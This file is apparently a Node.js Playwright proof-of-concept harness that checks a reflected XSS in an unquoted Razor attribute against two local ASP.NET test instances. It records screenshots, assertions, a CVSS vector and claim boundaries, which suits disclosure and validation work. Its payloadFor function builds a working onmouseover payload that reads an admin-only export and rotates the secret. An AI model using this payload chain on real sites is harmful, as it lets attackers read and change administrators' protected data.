const crypto = require('node:crypto');
const fs = require('node:fs');
const path = require('node:path');
const { spawn, execFileSync } = require('node:child_process');
const { chromium } = require('playwright');

const root = __dirname;
const evidenceDir = path.resolve(process.env.PRN_EVIDENCE_DIR || path.join(root, 'evidence'));
const dotnet = process.env.DOTNET_BIN || 'dotnet';
const appDll = path.join(root, 'bin', 'Release', 'net11.0', 'RazorReflectedPrn.dll');
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

const instances = [
  {
    id: 'alpha', port: 5311,
    adminToken: 'alpha-admin-session-c7064a',
    initialSecret: 'admin-api-key=GLACIER-ALPHA-52f7bd91',
    rotatedSecret: 'admin-api-key=CASCADE-ALPHA-83d1ea47',
  },
  {
    id: 'beta', port: 5322,
    adminToken: 'beta-admin-session-6af231',
    initialSecret: 'admin-api-key=GLACIER-BETA-761bdc20',
    rotatedSecret: 'admin-api-key=CASCADE-BETA-3f805a19',
  },
];

function payloadFor(instance) {
  return [
    'x ',
    `onmouseover=document.getElementById('execution').textContent='XSS_EXECUTED_${instance.id}';`,
    "setTimeout(()=>fetch('/admin/export').then(r=>r.text()).then(t=>{",
    "document.getElementById('leak').textContent=t;",
    "return(fetch('/admin/rotate',{method:'POST'}))",
    "}).then(()=>fetch('/admin/export')).then(r=>r.text()).then(t=>",
    "document.getElementById('after').textContent=t),600)",
  ].join('');
}

function sha256(file) {
  return crypto.createHash('sha256').update(fs.readFileSync(file)).digest('hex');
}

async function waitForHealth(origin, child) {
  for (let i = 0; i < 120; i++) {
    if (child.exitCode !== null) throw new Error(`Instance exited before health check: ${origin}, exit=${child.exitCode}`);
    try { const response = await fetch(`${origin}/health`); if (response.ok) return; } catch {}
    await sleep(250);
  }
  throw new Error(`Timed out waiting for ${origin}`);
}

async function stop(child) {
  if (!child || child.exitCode !== null) return;
  child.kill('SIGTERM');
  await Promise.race([
    new Promise((resolve) => child.once('exit', resolve)),
    sleep(3000),
  ]);
  if (child.exitCode === null) child.kill('SIGKILL');
}

async function request(url, options = {}) {
  const response = await fetch(url, { redirect: 'manual', ...options });
  return { status: response.status, body: await response.text() };
}

async function requestWithCookie(url, token, options = {}) {
  return request(url, { ...options, headers: { ...(options.headers || {}), Cookie: `prn-session=${token}` } });
}

async function validateInstance(browser, instance) {
  const origin = `http://127.0.0.1:${instance.port}`;
  const payload = payloadFor(instance);
  const craftedUrl = `${origin}/Reflect?payload=${encodeURIComponent(payload)}`;
  const quotedUrl = `${origin}/ReflectQuoted?payload=${encodeURIComponent(payload)}`;

  const anonymousExport = await request(`${origin}/admin/export`);
  const anonymousRotate = await request(`${origin}/admin/rotate`, { method: 'POST' });
  const anonymousContext = await browser.newContext({ viewport: { width: 1440, height: 900 } });
  const anonymous = await anonymousContext.newPage();
  await anonymous.goto(`${origin}/admin/export`, { waitUntil: 'networkidle' });
  const anonymousBody = await anonymous.textContent('body');
  await anonymous.screenshot({ path: path.join(evidenceDir, `${instance.id}-01-anonymous-control.png`), fullPage: true });
  await anonymousContext.close();

  const adminContext = await browser.newContext({ viewport: { width: 1440, height: 900 } });
  const admin = await adminContext.newPage();
  await admin.goto(`${origin}/login-admin`, { waitUntil: 'networkidle' });

  await admin.goto(quotedUrl, { waitUntil: 'networkidle' });
  const quotedAttributes = await admin.locator('#target').evaluate((element) =>
    Object.fromEntries([...element.attributes].map((attribute) => [attribute.name, attribute.value])));
  await sleep(1200);
  const quotedState = await (await admin.request.get(`${origin}/state`)).json();
  const quotedExecution = await admin.textContent('#execution');
  const quotedLeak = await admin.textContent('#leak');
  const quotedAfter = await admin.textContent('#after');

  await admin.goto(craftedUrl, { waitUntil: 'domcontentloaded' });
  const unsafeAttributes = await admin.locator('#target').evaluate((element) =>
    Object.fromEntries([...element.attributes].map((attribute) => [attribute.name, attribute.value])));
  const unsafeOuterHtml = await admin.locator('#target').evaluate((element) => element.outerHTML);
  console.log(JSON.stringify({ instance: instance.id, unsafeAttributes, unsafeOuterHtml }));
  await admin.locator('#target').scrollIntoViewIfNeeded();
  await admin.mouse.move(1, 1);
  await admin.locator('#target').hover({ force: true });
  await admin.waitForFunction(
    (id) => document.getElementById('execution')?.textContent === `XSS_EXECUTED_${id}`,
    instance.id,
    { timeout: 10000 },
  );
  await admin.screenshot({ path: path.join(evidenceDir, `${instance.id}-02-exploit.png`), fullPage: true });
  await admin.waitForFunction(
    (expected) => document.getElementById('after')?.textContent === expected,
    instance.rotatedSecret,
    { timeout: 15000 },
  );

  const execution = await admin.textContent('#execution');
  const beforeExport = await admin.textContent('#leak');
  const afterExport = await admin.textContent('#after');
  await admin.screenshot({ path: path.join(evidenceDir, `${instance.id}-03-impact.png`), fullPage: true });
  const state = await (await admin.request.get(`${origin}/state`)).json();
  const cookies = await adminContext.cookies(origin);
  await adminContext.close();

  const assertions = {
    anonymousExportDenied: anonymousExport.status === 403 && anonymousExport.body.includes('403 Forbidden'),
    anonymousRotateDenied: anonymousRotate.status === 403,
    anonymousScreenshotDenied: anonymousBody.includes('403 Forbidden'),
    attackerRequiresNoApplicationSession: true,
    administratorCookieHttpOnly: cookies.some((cookie) => cookie.name === 'prn-session' && cookie.httpOnly),
    quotedControlSingleAttribute: !Object.hasOwn(quotedAttributes, 'onmouseover'),
    quotedControlDidNotExecute: quotedExecution === 'No client action observed' && quotedLeak.includes('has not been loaded') && quotedAfter.includes('has not been loaded'),
    quotedControlStateUnchanged: quotedState.adminApiKey === instance.initialSecret,
    unquotedAttributeSplit: typeof unsafeAttributes.onmouseover === 'string' && unsafeAttributes.onmouseover.includes(`XSS_EXECUTED_${instance.id}`),
    victimHoverExecution: execution === `XSS_EXECUTED_${instance.id}`,
    protectedSecretRead: beforeExport === instance.initialSecret,
    protectedSecretChanged: afterExport === instance.rotatedSecret,
    processStateChanged: state.adminApiKey === instance.rotatedSecret,
    isolatedInstanceLabel: state.instance === instance.id,
  };

  if (Object.values(assertions).includes(false)) {
    throw new Error(`${instance.id} assertion failure: ${JSON.stringify({ assertions, anonymousExport, anonymousRotate, quotedAttributes, quotedState, quotedExecution, unsafeAttributes, unsafeOuterHtml, execution, beforeExport, afterExport, state, cookies })}`);
  }

  return {
    id: instance.id,
    origin,
    craftedUrl,
    payload,
    anonymousControls: { export: anonymousExport, rotate: anonymousRotate },
    quotedControl: { url: quotedUrl, attributes: quotedAttributes, state: quotedState, execution: quotedExecution, leak: quotedLeak, after: quotedAfter },
    unsafeAttributes,
    unsafeOuterHtml,
    execution,
    beforeExport,
    afterExport,
    state,
    cookies: cookies.map(({ name, httpOnly, sameSite, secure }) => ({ name, httpOnly, sameSite, secure })),
    assertions,
    screenshots: [
      `${instance.id}-01-anonymous-control.png`,
      `${instance.id}-02-exploit.png`,
      `${instance.id}-03-impact.png`,
    ],
  };
}

(async () => {
  fs.rmSync(evidenceDir, { recursive: true, force: true });
  fs.mkdirSync(evidenceDir, { recursive: true });

  const children = [];
  for (const instance of instances) {
    const origin = `http://127.0.0.1:${instance.port}`;
    const child = spawn(dotnet, [appDll, '--urls', origin], {
      cwd: root,
      env: {
        ...process.env,
        ASPNETCORE_URLS: origin,
        ASPNETCORE_ENVIRONMENT: 'Production',
        PRN_INSTANCE: instance.id,
        PRN_ADMIN_COOKIE: instance.adminToken,
        PRN_INITIAL_SECRET: instance.initialSecret,
        PRN_ROTATED_SECRET: instance.rotatedSecret,
      },
      stdio: ['ignore', 'pipe', 'pipe'],
    });
    const logFile = path.join(evidenceDir, `${instance.id}-server.log`);
    const stream = fs.createWriteStream(logFile);
    child.stdout.pipe(stream); child.stderr.pipe(stream);
    children.push({ instance, child, logFile, stream });
  }

  const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
  try {
    for (const item of children) await waitForHealth(`http://127.0.0.1:${item.instance.port}`, item.child);

    const alphaResult = await validateInstance(browser, instances[0]);
    const betaResult = await validateInstance(browser, instances[1]);

    const alphaOnBeta = await requestWithCookie(`http://127.0.0.1:${instances[1].port}/admin/export`, instances[0].adminToken);
    const betaOnAlpha = await requestWithCookie(`http://127.0.0.1:${instances[0].port}/admin/export`, instances[1].adminToken);
    const alphaCorrect = await requestWithCookie(`http://127.0.0.1:${instances[0].port}/admin/export`, instances[0].adminToken);
    const betaCorrect = await requestWithCookie(`http://127.0.0.1:${instances[1].port}/admin/export`, instances[1].adminToken);

    const isolation = {
      distinctPids: children[0].child.pid !== children[1].child.pid,
      distinctPorts: instances[0].port !== instances[1].port,
      distinctAdminTokens: instances[0].adminToken !== instances[1].adminToken,
      distinctInitialSecrets: instances[0].initialSecret !== instances[1].initialSecret,
      distinctRotatedSecrets: instances[0].rotatedSecret !== instances[1].rotatedSecret,
      alphaTokenRejectedByBeta: alphaOnBeta.status === 403,
      betaTokenRejectedByAlpha: betaOnAlpha.status === 403,
      alphaTokenAcceptedByAlpha: alphaCorrect.status === 200 && alphaCorrect.body === instances[0].rotatedSecret,
      betaTokenAcceptedByBeta: betaCorrect.status === 200 && betaCorrect.body === instances[1].rotatedSecret,
    };
    if (Object.values(isolation).includes(false)) throw new Error(`Isolation assertion failure: ${JSON.stringify({ isolation, alphaOnBeta, betaOnAlpha, alphaCorrect, betaCorrect })}`);

    const evidence = {
      status: 'PRN_REFLECTED_R4_MULTI_INSTANCE_GATE_PASS',
      target: {
        sdk: execFileSync(dotnet, ['--version'], { encoding: 'utf8', cwd: root }).trim(),
        framework: 'Microsoft.AspNetCore.App 11.0.1',
        sourceTag: 'v11.0.1',
        sourceCommit: 'eaa350d1b3433cb72cdc1c80529274914e73374e',
      },
      browser: { name: 'Chromium', version: browser.version(), headless: true },
      processes: children.map(({ instance, child }) => ({ id: instance.id, pid: child.pid, port: instance.port })),
      instances: [alphaResult, betaResult],
      crossInstanceControls: { alphaOnBeta, betaOnAlpha, alphaCorrect, betaCorrect },
      isolation,
      cvssCandidate: {
        vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N',
        rationale: 'The URL-crafting attacker requires no target-application account; the administrator must open the crafted top-level URL and interact with its document action.',
      },
      claimBoundary: {
        established: [
          'An unauthenticated attacker can place the payload entirely in a reflected query value; no storage or application session is required for the attacker.',
          'A logged-in administrator opening the crafted top-level URL causes the unquoted Razor attribute to split into a real onmouseover attribute.',
          'The administrator interaction represented by hovering the document action fires the injected handler, which reads and changes instance-specific administrator-only state.',
          'The identical quoted dynamic attribute remains a single inert attribute and leaves protected state unchanged.',
          'The chain reproduces independently in two isolated application processes with reciprocal cookie rejection.',
        ],
        notEstablished: [
          'Execution without administrator interaction.',
          'A:L/A:H, one-action cross-instance propagation, tenant boundary, shared control plane, Microsoft-hosted fleet, or R5 platform reach.',
        ],
      },
      completedAt: new Date().toISOString(),
    };

    fs.writeFileSync(path.join(evidenceDir, 'prn-r4-evidence.json'), `${JSON.stringify(evidence, null, 2)}\n`);
    fs.writeFileSync(path.join(evidenceDir, 'RESULT.txt'), [
      'PRN_REFLECTED_GATE=PASS',
      'ATTACKER_APPLICATION_PRIVILEGES=NONE',
      'ADMINISTRATOR_INTERACTION=CRAFTED_TOP_LEVEL_URL_AND_DOCUMENT_HOVER',
      'VICTIM_HOVER_EXECUTION=PASS',
      'QUOTED_CONTROL=PASS',
      'PROTECTED_READ_WRITE=PASS',
      'R4_MULTI_INSTANCE_GATE=PASS',
      'CVSS_CANDIDATE=CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N',
      'REACH_CANDIDATE=R4_MULTI_INSTANCE',
      'R5_PLATFORM_WIDE=NOT_ESTABLISHED',
      '',
    ].join('\n'));

    const allFiles = fs.readdirSync(evidenceDir).filter((name) => fs.statSync(path.join(evidenceDir, name)).isFile()).sort();
    fs.writeFileSync(path.join(evidenceDir, 'SHA256SUMS'), `${allFiles.map((name) => `${sha256(path.join(evidenceDir, name))}  ${name}`).join('\n')}\n`);
    console.log(JSON.stringify(evidence, null, 2));
  } finally {
    await browser.close();
    for (const item of children) {
      await stop(item.child);
      item.stream.end();
    }
  }
})().catch((error) => { console.error(error); process.exitCode = 1; });
